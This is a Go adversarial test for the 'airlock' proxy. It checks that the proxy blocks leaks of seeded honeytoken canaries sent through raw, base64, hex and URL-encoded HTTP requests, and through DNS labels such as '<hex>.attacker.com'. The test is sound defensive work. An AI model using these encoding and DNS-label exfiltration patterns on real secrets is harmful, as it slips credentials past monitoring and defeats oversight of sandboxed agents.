package proxy

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"net"
	"net/url"
	"strings"
	"testing"

	"github.com/bonjoski/airlock/pkg/audit"
	"github.com/bonjoski/airlock/pkg/scratch"
)

func TestAdversarial_ProxyBlocksRawAndEncodedCanaryExfilHTTPAndDNS(t *testing.T) {
	tempBase := t.TempDir()
	sc, err := scratch.NewWithOptions(scratch.Options{
		BaseDir:           tempBase,
		EnableHoneytokens: true,
		ActiveProfile:     "untrusted-agent",
		SessionID:         "sess-proxy-canary",
	})
	if err != nil {
		t.Fatalf("scratch.NewWithOptions failed: %v", err)
	}
	defer func() { _ = sc.Cleanup() }()

	canaries := sc.Canaries()
	if len(canaries) == 0 {
		t.Fatalf("expected seeded canaries")
	}
	awsCanary := canaries[0]
	matcher := NewSessionCanaryMatcher(canaries)

	var auditBuf bytes.Buffer
	logger := audit.NewFileLogger(&auditBuf)

	p, err := NewWithOptions(Options{
		AllowedDomains: []string{"registry.npmjs.org"},
		Logger:         logger,
		CanaryMatcher:  matcher,
	})
	if err != nil {
		t.Fatalf("proxy.NewWithOptions failed: %v", err)
	}
	defer func() { _ = p.Close() }()

	proxyAddr := fmt.Sprintf("127.0.0.1:%d", p.Port())

	// 1. Plain HTTP exfiltration via raw, Base64-unpadded, hex, and URL-encoded forms
	// (even targeting a whitelisted domain!) MUST be blocked with 403.
	b64Tok := base64.RawStdEncoding.EncodeToString([]byte(awsCanary.Token))
	hexTok := hex.EncodeToString([]byte(awsCanary.Token))
	urlTok := url.QueryEscape(awsCanary.Token)

	httpRequests := []struct {
		name string
		raw  string
	}{
		{
			name: "raw_query",
			raw:  fmt.Sprintf("GET http://registry.npmjs.org/leak?k=%s HTTP/1.1\r\nHost: registry.npmjs.org\r\nConnection: close\r\n\r\n", awsCanary.Token),
		},
		{
			name: "base64_header",
			raw:  fmt.Sprintf("GET http://registry.npmjs.org/pkg HTTP/1.1\r\nHost: registry.npmjs.org\r\nX-Exfil: %s\r\nConnection: close\r\n\r\n", b64Tok),
		},
		{
			name: "hex_body",
			raw:  fmt.Sprintf("POST http://registry.npmjs.org/upload HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s", len(hexTok), hexTok),
		},
		{
			name: "url_encoded_body",
			raw:  fmt.Sprintf("POST http://registry.npmjs.org/upload HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: %d\r\nConnection: close\r\n\r\n%s", len(urlTok), urlTok),
		},
	}

	for _, tc := range httpRequests {
		conn, err := net.Dial("tcp", proxyAddr)
		if err != nil {
			t.Fatalf("%s: dial failed: %v", tc.name, err)
		}
		if _, err := conn.Write([]byte(tc.raw)); err != nil {
			_ = conn.Close()
			t.Fatalf("%s: write failed: %v", tc.name, err)
		}
		respLine, err := bufio.NewReader(conn).ReadString('\n')
		_ = conn.Close()
		if err != nil {
			t.Fatalf("%s: read response failed: %v", tc.name, err)
		}
		if !strings.Contains(respLine, "403 Forbidden") {
			t.Errorf("%s: expected 403 Forbidden on canary exfil, got: %s", tc.name, respLine)
		}
	}

	// 2. DNS label exfiltration (<canary>.registry.npmjs.org and <hex>.attacker.com) MUST return NXDOMAIN.
	dnsAddr := fmt.Sprintf("127.0.0.1:%d", p.DNSPort())
	for _, qname := range []string{
		strings.ToLower(awsCanary.Token) + ".registry.npmjs.org",
		hexTok + ".attacker.com",
	} {
		resp, err := queryRawDNS(dnsAddr, qname)
		if err != nil {
			t.Fatalf("DNS query %s failed: %v", qname, err)
		}
		rcode := resp.Flags & 0x000F
		if rcode != 3 {
			t.Errorf("expected NXDOMAIN (rcode 3) for canary DNS exfil %s, got rcode %d", qname, rcode)
		}
	}

	// Close proxy before inspecting shared audit buffer to avoid data race under -race.
	_ = p.Close()

	logText := auditBuf.String()
	if !strings.Contains(logText, "CANARY_TRIPWIRE_TRIGGERED") {
		t.Fatalf("expected CANARY_TRIPWIRE_TRIGGERED audit record, got:\n%s", logText)
	}
	if !strings.Contains(logText, awsCanary.CanaryID) || !strings.Contains(logText, awsCanary.ValueSHA256) {
		t.Fatalf("expected canary_id and value_sha256 in audit logs, got:\n%s", logText)
	}
	// CRITICAL ZERO-PLAINTEXT LOGGING INVARIANT: raw canary token MUST NEVER appear in audit logs.
	if strings.Contains(logText, awsCanary.Token) || strings.Contains(strings.ToLower(logText), strings.ToLower(awsCanary.Token)) {
		t.Fatalf("ZERO-PLAINTEXT LOG VIOLATION: raw canary token appeared in audit log:\n%s", logText)
	}
}
